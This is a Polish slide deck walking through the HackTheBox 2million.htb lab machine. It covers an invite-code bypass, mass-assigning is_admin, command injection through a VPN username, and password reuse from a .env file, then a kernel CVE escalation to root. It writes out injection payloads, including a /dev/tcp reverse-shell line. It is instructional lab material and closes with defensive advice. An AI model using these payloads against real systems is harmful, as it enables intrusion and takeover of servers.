---
theme: none
canvasWidth: 1920
aspectRatio: 16/9
fonts:
  provider: none
transition: fade
mdc: true
layout: default
---

<div class="boot">
  <div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; HackTheBox</div>
  <div class="boot-col">
    <h1>2million<span class="dim">.htb</span></h1>
    <p class="sub">Jan Ludwina, Jakub Moszyński</p>
    <pre class="banner">Nmap scan report for 2million.htb (10.129.229.66)
22/tcp open  ssh   OpenSSH 8.9p1 (Ubuntu)
80/tcp open  http  nginx</pre>
  </div>
  <figure class="meme">
    <img src="/the-chinese.jpg" alt="Make the Chinese do it" />
    <figcaption>Odmowy były częścią procesu</figcaption>
  </figure>
</div>

<style scoped>
.boot { position: absolute; inset: 0; box-sizing: border-box; padding: 90px 110px; display: flex; align-items: center; gap: 72px; }
.boot-col { flex: 1; min-width: 0; }
.boot h1 { font-size: 112px; line-height: 1; color: var(--fg); }
.boot .sub { font-size: 32px; margin-top: 20px; color: var(--dim); }
.banner { align-self: flex-start; font-size: 21px; color: var(--dim); border-left: 2px solid var(--grid); margin-top: 48px; }
.meme { flex: none; width: 540px; margin: 0; }
.meme img { width: 100%; display: block; border: 1px solid var(--grid); border-radius: 6px; }
.meme figcaption { font-size: 20px; color: var(--dim); margin-top: 14px; text-align: center; }
</style>

<!--
2million.htb — jedna z maszyn HackTheBox. Cel: dwie flagi (user i root).
Prowadzę całość z jednej powłoki. Zanim wejdziemy w kroki — rozpoznanie.
-->

---
layout: default
---

<div class="fc">
<div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; <SlideCurrentNo/>/<SlidesTotal/></div>
<h2 class="fctitle">Początek</h2>

<div class="split">
<div class="main">
<div class="term fc-term">
<p class="note"># co w ogóle nasłuchuje, pełny skan portów</p>
<p class="cmd">nmap -sV -p- 10.129.229.66</p>
<p class="out"><span class="cyan">22/tcp</span> open  ssh   OpenSSH 8.9p1 (Ubuntu)</p>
<p class="out"><span class="cyan">80/tcp</span> open  http  nginx</p>

<p class="note"># 22: OpenSSH aktualny, zero poświadczeń → ślepy zaułek</p>
<p class="cmd">ssh root@10.129.229.66</p>
<p class="out">root@10.129.229.66's password: <span class="dim">_ (nic nie mamy)</span></p>

<p class="note"># 80 po IP: nginx nie oddaje treści, odsyła do nazwy</p>
<p class="cmd">curl -sI http://10.129.229.66</p>
<p class="out">HTTP/1.1 <span class="amber">301</span> Moved Permanently</p>
<p class="out">Location: http://<span class="green">2million.htb</span>/</p>

<p class="note"># to vhost, rozwiązujemy nazwę ręcznie i dopiero wtedy strona żyje</p>
<p class="cmd">echo '10.129.229.66  2million.htb' | sudo tee -a /etc/hosts</p>
<p class="cmd">curl -sI http://2million.htb/</p>
<p class="out">HTTP/1.1 <span class="green">200 OK</span></p>
</div>
</div>

<Shot src="/shots/site.png" url="http://2million.htb/" caption="Strona odpowiada dopiero po wpisie w /etc/hosts" fit="contain" />
</div>
</div>

<style scoped>
.fc { position: absolute; inset: 0; box-sizing: border-box; padding: 64px 90px; display: flex; flex-direction: column; justify-content: center; }
.fctitle { font-size: 46px; margin-bottom: 24px; padding-bottom: 18px; border-bottom: 2px solid var(--grid); }
.fc-term { font-size: 25px; line-height: 1.5; }
.fc-term p { margin: 0; }
.fc-term .note { color: var(--dim); margin-top: 18px; }
.fc-term .note:first-child { margin-top: 0; }
.fc-term .cmd::before { content: '$ '; color: var(--green); }
.fc-term .out { color: var(--fg); padding-left: 18px; }
.fc .result { margin-top: 28px; }
</style>

<!--
Zaczynamy od zera: nmap pokazuje dwa porty. SSH aktualne i bez hasła — odpada.
HTTP po IP tylko przekierowuje na 2million.htb, więc dopisuję nazwę do /etc/hosts.
Dopiero wtedy aplikacja odpowiada i mamy od czego zacząć.
-->

---
layout: default
---

<div class="recon">
<div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; <SlideCurrentNo/>/<SlidesTotal/></div>
<div class="sheet">
<h2 class="rtitle">Rozpoznanie</h2>
<div class="term-label">nmap -p 22,80 -sV &nbsp;+&nbsp; curl -I -H 'Host: 2million.htb'</div>
<table class="ports">
<thead>
<tr><th>port</th><th>usługa</th><th>obserwacja</th></tr>
</thead>
<tbody>
<tr><td class="cyan">22/tcp</td><td>OpenSSH 8.9p1</td><td class="dim">brak podatności</td></tr>
<tr><td class="cyan">80/tcp</td><td>nginx</td><td class="dim">bez TLS, bez podatności, wymaga <span class="green">Host: 2million.htb</span></td></tr>
</tbody>
</table>
<ul class="facts">
<li>nieznane ścieżki lecą na <span class="green">/404</span>, więc zgadywanie katalogów nie ma sensu</li>
<li>SSH bez hasła odpada, zostaje <b class="green">aplikacja web</b></li>
</ul>
</div>
</div>

<style scoped>
.recon { position: absolute; inset: 0; box-sizing: border-box; padding: 56px 90px; display: flex; flex-direction: column; justify-content: center; }
.rtitle { font-size: 50px; margin-bottom: 20px; padding-bottom: 18px; border-bottom: 2px solid var(--grid); }
.ports { margin: 28px 0 40px; font-size: 30px; }
.ports th { font-size: 22px; }
.facts { list-style: none; padding: 0; margin: 0; font-size: 32px; display: flex; flex-direction: column; gap: 22px; max-width: 1500px; }
.facts li::before { content: '· '; color: var(--green); }
.facts b { font-weight: 700; }
</style>

<!--
Dwa porty. SSH pyta o hasło/klucz których nie mamy — odkładamy.
nginx ukrywa wersję i wymaga nagłówka Host 2million.htb (vhost).
Nieistniejące ścieżki lecą na /404, więc ślepy fuzzing katalogów jałowy —
czytamy aplikację i jej API zamiast zgadywać.
-->

---
layout: step
step: "01"
at: 0
title: "Zaproszenie: który plik"
---

<div class="split">
<div class="main">
<div class="prose">
  <p><span class="q">/invite</span> chce kodu zaproszenia, którego nie mamy.</p>
  <p>Skan treści wyławia pliki JS. Jeden jest własny i mały, to <span class="q">inviteapi.min.js</span>. Reszta to biblioteki.</p>
  <p>Narzędzia czytają biblioteki, ale ten plik jest spakowany. Bierzemy go na warsztat ręcznie.</p>
</div>
</div>

<div class="ev">
<pre class="term"><span class="dim">$</span> feroxbuster -u http://2million.htb <span class="dim">-C 301</span>
<span class="dim">──────────────────────────────────</span>
<span class="cyan">200</span>   <span class="amber">637c</span>  /js/<span class="amber">inviteapi.min.js</span>
<span class="cyan">200</span>  145k  /js/htb-frontend.min.js  <span class="dim">lib</span>
<span class="cyan">200</span>        /invite  /login  /register
<span class="cyan">401</span>        /api
<span class="cyan">405</span>        /api/v1/user/register
<span class="cyan">405</span>        /api/v1/invite/verify</pre>
<div class="cap">22 trafienia po odfiltrowaniu 301, a inviteapi.min.js to jedyny własny i mały plik</div>
</div>
</div>

<!--
Nie mamy kodu zaproszenia. Ślepe zgadywanie ścieżek pada na catch-all,
ale skan treści po odfiltrowaniu 301 zwraca realne pliki i endpointy.
inviteapi.min.js jest swój i ma 637 B; jsluice go nie czyta (spakowany) —
dlatego bierzemy go ręcznie.
-->

---
layout: step
step: "01"
at: 0
title: "Zaproszenie: rozszyfrowanie pliku"
---

<div class="split">
<div class="main">
<div class="prose">
  <p>Jedna linia <span class="q">eval(p,a,c,k,e,d)</span> z listą tokenów na końcu to podpis <b>packera Dean Edwards</b>.</p>
  <p>Sam się rozwija. Zamiast go uruchomić, podmieniamy <code>eval</code> na <code>console.log</code>, a on wypisuje swoje źródło.</p>
  <p>Zostają dwie funkcje, a w nich dwa endpointy.</p>
</div>
</div>

<div class="ev">
<pre class="term packed">eval(function(p,a,c,k,e,d){…}(
'1 i(4){h 8={"4":4};$.9({…})}…',
24,24,'response|function|log|console|
…|generate|verify'.split('|'),0,{}))</pre>
<div class="cap">surowy plik (637 B), packer Dean Edwards</div>
<pre class="term">function <span class="c">makeInviteCode</span>(){
  $.ajax({type:"POST",
    url:<span class="amber">'/api/v1/invite/how/to/generate'</span>})}
function <span class="c">verifyInviteCode</span>(code){
  $.ajax({type:"POST",data:{code},
    url:<span class="amber">'/api/v1/invite/verify'</span>})}</pre>
<div class="cap">po podmianie <span class="c">eval</span> → <span class="c">console.log</span></div>
</div>
</div>

<!--
Plik to jedna linia eval(p,a,c,k,e,d) — packer Dean Edwards.
Nie uruchamiamy go; podmieniam eval na console.log i wypisuje swoje źródło.
Wychodzą dwie funkcje i dwa endpointy invite: verify i how/to/generate.
-->

---
layout: step
step: "01"
at: 0
title: "Zaproszenie: podpowiedź serwera"
---

<div class="split">
<div class="main">
<div class="prose">
  <p>Czego wysłać mówi sama funkcja: <span class="q">makeInviteCode()</span> to goły POST, bez parametrów.</p>
  <p>Serwer odsyła zaszyfrowaną podpowiedź i sam zdradza szyfr, <span class="hole">ROT13</span>. Po odkodowaniu wskazuje kolejny endpoint, <span class="q">/invite/generate</span>.</p>
</div>
</div>

<div class="ev">
<pre class="term"><span class="dim">$</span> curl -sX POST …/invite/how/to/generate
{
  "0": 200, "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur
      vaivgr pbqr, znxr n CBFG erdhrfg
      gb /ncv/i1/vaivgr/trarengr",
    "enctype": "<span class="amber">ROT13</span>"
  },
  "hint": "Data is encrypted ..."
}
<span class="dim"># ROT13 →</span> "make a POST request to
<span class="dim">#</span> /api/v1/invite/<span class="amber">generate</span>"</pre>
<div class="cap">dokładna odpowiedź /how/to/generate</div>
</div>
</div>

<!--
makeInviteCode() to POST bez parametrów — wiemy to z rozpakowanej funkcji.
Serwer odsyła data zaszyfrowane w ROT13 plus pole enctype i hint.
Po odkodowaniu wskazuje /api/v1/invite/generate.
-->

---
layout: step
step: "01"
at: 1
title: "Zaproszenie: kod i konto"
---

<div class="split">
<div class="main">
<div class="prose">
  <p><span class="q">generate</span> daje kod w base64. Jest jednorazowy, więc bierzemy go tuż przed rejestracją.</p>
  <p>register, potem login, i mamy <span class="got">sesję</span>. Wciąż zwykły user, reszta API nadal za 401.</p>
</div>
</div>

<div class="ev">
<pre class="term"><span class="dim">$</span> curl -sX POST …/invite/generate
{"0":200,"success":1,
 "data":{"code":"<span class="cyan">SzhGTFU…=</span>","format":"encoded"}}
<span class="dim"># base64 →</span> <span class="cyan">K8FLU-BDIVW-OZB1I-49I86</span>
<span class="dim">──────────────────────────────────</span>
<span class="dim">$</span> curl …/user/register -d "code=K8FLU-…&amp;…"
<span class="dim">$</span> curl …/user/login -c cookies.txt
<span class="dim"># →</span> <span class="got">sesja (cookie)</span></pre>
<div class="cap">generate → kod, potem register i login → sesja</div>
</div>
</div>

<!--
generate daje kod w base64; kod jest jednorazowy — generuję tuż przed rejestracją.
register z kodem, potem login dają sesję zwykłego użytkownika.
-->

---
layout: step
step: "02"
at: 1
title: "Eskalacja: mapa tras"
---

<div class="split">
<div class="main">
<div class="prose">
  <p>Po zalogowaniu pukamy w korzeń API. Anonowi dawał 401, ale z sesją <span class="q">GET /api/v1</span> wysypuje cały spis tras.</p>
  <p>Są w nim też trasy admina, w tym <span class="hole">settings/update</span>. A sami jesteśmy wciąż <code>is_admin: 0</code>.</p>
</div>
</div>

<div class="ev">
<pre class="term"><span class="dim">$</span> curl -s …/api/v1                 <span class="dim"># anon</span>
401
<span class="dim">$</span> curl -s -b cookies.txt …/api/v1  <span class="dim"># z sesją</span>
{"v1":{
 "user":{
  "GET":{ "/api/v1":"Route List", …,
          "/api/v1/user/vpn/generate": … },
  "POST":{ "/api/v1/user/register": …, … }},
 "admin":{
  "GET": { "/api/v1/admin/auth": … },
  "POST":{ "/api/v1/admin/vpn/generate": … },
  "PUT": { <span class="amber">"/api/v1/admin/settings/update"</span>:
           "Update user settings" }}}}</pre>
<div class="cap">GET /api/v1: 401 bez sesji, pełna mapa z sesją</div>
</div>
</div>

<!--
Zalogowani powtarzamy recon API. GET /api/v1 był 401 dla anona,
z sesją zwraca pełny spis tras — także admina, w tym settings/update.
user/auth potwierdza is_admin:0 — trasa jest widoczna, ale jeszcze zakazana.
-->

---
layout: step
step: "02"
at: 2
title: "Eskalacja: nie chroniony update"
---

<div class="split">
<div class="main">
<div class="prose">
  <p>Okazuje się, że <span class="q">settings/update</span> nikogo nie sprawdza. Wpisujemy sobie <span class="hole">is_admin: 1</span>.</p>
  <p><span class="q">admin/auth</span> przeskakuje na true, więc jesteśmy <span class="got">web-adminem</span>. Otwiera się <span class="q">admin/vpn/generate</span>, które sięga do systemu.</p>
</div>
</div>

<div class="ev">
<pre class="term"><span class="dim">$</span> curl -X PUT …/admin/settings/update \
    -H 'Content-Type: application/json' \
    -d '{"email":"…","is_admin":<span class="amber">1</span>}'
{"id":13,"username":"hktr428","is_admin":<span class="got">1</span>}
<span class="dim">──────────────────────────────────</span>
<span class="dim">$</span> curl …/admin/auth
{"message":<span class="got">true</span>}   <span class="dim"># wcześniej: false</span></pre>
<div class="cap">formularz → „Invalid content type", a JSON z is_admin → 200</div>
</div>
</div>

<!--
Tańsze obejścia martwe (przekreślone). PUT settings/update: brak kontroli roli,
mass-assign is_admin, ale wymaga JSON (forma = Invalid content type).
admin/auth przechodzi na true — jesteśmy web-adminem.
-->

---
layout: step
step: "03"
at: 2
title: "RCE: punkt wejścia"
---

<div class="split">
<div class="main">
<div class="prose">
  <p>Admin ma tylko jedną trasę z wejściem, <span class="q">admin/vpn/generate</span>, czyli „VPN dla wskazanego użytkownika".</p>
  <p>Jej bliźniak <span class="q">user/vpn/generate</span> zdradza mechanizm: <b>username ląduje w Subject certyfikatu</b>. Backend buduje cert z tej nazwy.</p>
  <p>Zmyślona nazwa przechodzi żywcem do certu, bo nic jej nie sprawdza.</p>
</div>
</div>

<div class="ev">
<pre class="term"><span class="dim">$</span> POST …/user/vpn/generate        <span class="dim"># bliźniak</span>
Subject: … O=<span class="cyan">hktr428</span>, CN=<span class="cyan">hktr428</span>   <span class="dim"># nasz user</span>
<span class="dim">──────────────────────────────────</span>
<span class="dim">$</span> POST …/admin/vpn/generate
    {"username":"<span class="amber">ghostuser123</span>"}
→ 200, .ovpn
Subject: … CN=<span class="amber">ghostuser123</span>   <span class="dim"># dowolna nazwa, 1:1</span></pre>
<div class="cap">username trafia do certu, a dowolna wartość przechodzi bez walidacji</div>
</div>
</div>

<!--
admin/vpn/generate bierze username (for specific user). Bliźniak user/vpn/generate
pokazuje, że username ląduje w Subject certu (openssl). Zmyślona nazwa ghostuser123
przechodzi 1:1 do certu — wejście jest nieweryfikowane i trafia do komendy.
-->

---
layout: step
step: "03"
at: 3
title: "RCE: dowód i powłoka"
---

<div class="split">
<div class="main">
<div class="prose">
  <p>Zanim payload, najpierw dowód. Dokładamy <code>;sleep 8</code> i odpowiedź faktycznie się spóźnia, więc polecenia się wykonują.</p>
  <p><code>$()</code> wrzuca wynik komendy w cert, więc tędy czytamy wyjście. CN zdradza, kim jesteśmy.</p>
  <p>Na koniec reverse shell i mamy pełną powłokę <span class="got">www-data</span>.</p>
</div>
</div>

<div class="ev">
<div class="oracle">
  <div class="obar base"><div class="lbl">username zwykły</div><div class="track"><div class="fill"></div><div class="num">~0.2 s</div></div></div>
  <div class="obar hit"><div class="lbl">username <code>;sleep 8</code></div><div class="track"><div class="fill">8.47 s</div></div></div>
</div>
<pre class="term"><span class="dim"># exfil wyniku przez cert</span>
{"username":"$(whoami)@$(hostname)"}
<span class="dim">→</span> CN=<span class="got">www-data@2million</span>
<span class="dim">──────────────────────────</span>
<span class="dim"># pełna powłoka</span>
username = "x;bash -i &gt;&amp; /dev/tcp/…"
<span class="dim">→</span> <span class="got">www-data</span></pre>
</div>
</div>

<!--
;sleep 8 realnie opóźnia odpowiedź (8,47 s) — ślepe wykonanie poleceń.
$() wstawia wynik komendy w Subject certu (exfil); CN pokazuje www-data@2million.
Potem reverse shell daje pełną powłokę www-data.
-->

---
layout: step
step: "04"
at: 4
title: "user.txt: reużycie hasła"
---

<div class="prose">
  <p>Flaga leży u admina, a www-data jej nie przeczyta. Trzeba zostać adminem.</p>
  <p>W webroocie leży <b>.env</b>, czytelny dla wszystkich, z hasłem do bazy.
    <span class="cmd-chip">/var/www/html/.env &nbsp;→&nbsp; <span class="a">DB_PASSWORD</span></span></p>
  <p>To samo hasło otwiera konto admina. Klasyczne reużycie: baza = system.
    <span class="cmd-chip">echo &lt;hasło&gt; | <span class="c">su - admin</span></span></p>
</div>

<ResultLine class="flag">user.txt &nbsp;=&nbsp; aecfed32bbb3055fdbf97ef0d6bf39ba</ResultLine>

<!--
www-data nie ma flagi usera — trzeba zostać adminem.
.env leży w webroocie, czytelny dla wszystkich; to samo hasło działa na konto unixowe.
su bierze hasło ze stdin, więc nie potrzeba tty, sshpass ani kluczy.
-->

---
layout: step
step: "05"
at: 5
title: "root.txt: CVE-2023-0386"
---

<div class="prose tight">
  <p>Lokalne ścieżki są czyste (SUID, cron, PwnKit, Dirty&nbsp;Pipe). Zostaje kernel.</p>
  <p>Mail admina wprost wskazuje OverlayFS/FUSE, a kernel jest sprzed poprawki → <span class="hole">CVE-2023-0386</span>.</p>
</div>

<div class="mechbar"><span class="amber">Mechanizm</span>, czyli dlaczego to daje roota:</div>

<CopyUpDiagram />

<ResultLine class="flag">./exp &nbsp;→&nbsp; root.txt &nbsp;=&nbsp; 3dd24e3bae4fa0c0244e61feae6516be</ResultLine>

<!--
Lokalne misconfigi odpadają po sweepie — zostaje kernel.
Mail admina wprost wskazuje OverlayFS/FUSE, a wersja kernela jest sprzed fixa.
Build robię w kontenerze (gcc na boxie zepsuty) i transferuję binarki; exploit odpala www-data.
-->

---
layout: default
---

<div class="ledger">
  <div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; <SlideCurrentNo/>/<SlidesTotal/></div>
  <div class="sheet">
  <h2 class="ltitle">Podsumowanie</h2>

  <table>
    <thead>
    <tr><th>krok</th><th>skąd wiedzieliśmy, że próbować</th><th>słabość</th><th>koszt</th></tr>
    </thead>
    <tbody>
    <tr><td class="green">zaproszenie</td><td>spakowany JS ujawnił endpointy, jedyny bez auth</td><td>packer po stronie klienta ukrywa 2 trasy</td><td class="dim">2 min</td></tr>
    <tr><td class="green">admin</td><td>spis tras z GET /api/v1, tańsze obejścia martwe</td><td>mass-assign <span class="amber">is_admin</span>, bez kontroli roli</td><td class="dim">1 żądanie</td></tr>
    <tr><td class="green">shell</td><td>orakl czasowy <code>;sleep 8</code> przed payloadem</td><td>username → polecenie powłoki (www-data)</td><td class="dim">1 żądanie</td></tr>
    <tr><td class="green">user flag</td><td>/home tylko admin, .env w webroocie</td><td>hasło z .env == hasło unixowe admina</td><td class="dim">2 pliki</td></tr>
    <tr><td class="green">root</td><td>mail + kernel 5.15.70, SUID/caps/cron czyste</td><td><span class="amber">CVE-2023-0386</span> OverlayFS</td><td class="dim">1 binarka</td></tr>
    </tbody>
  </table>

  <div class="flags">
    <span>user <span class="green">aecfed32bbb3055fdbf97ef0d6bf39ba</span></span>
    <span>root <span class="red">3dd24e3bae4fa0c0244e61feae6516be</span></span>
  </div>
  </div>
</div>

<style scoped>
.ledger { position: absolute; inset: 0; box-sizing: border-box; padding: 56px 80px; display: flex; flex-direction: column; justify-content: center; }
.ltitle { font-size: 44px; margin-bottom: 32px; padding-bottom: 18px; border-bottom: 2px solid var(--grid); }
.flags { margin-top: 44px; display: flex; gap: 64px; font-size: 24px; color: var(--dim); }
.flags .green, .flags .red { font-weight: 700; }
</style>

<!--
Żadna z tych słabości osobno nie oddaje boxa. Dopiero złożone w kolejności dają anon → root.
Obrona: nie ufaj klientowi (packer to nie kontrola dostępu), nigdy nie mass-assign pól uprawnień,
nie reużywaj haseł między bazą a systemem, i aktualizuj kernel — CVE-2023-0386 ma fix w 5.15.90.
-->
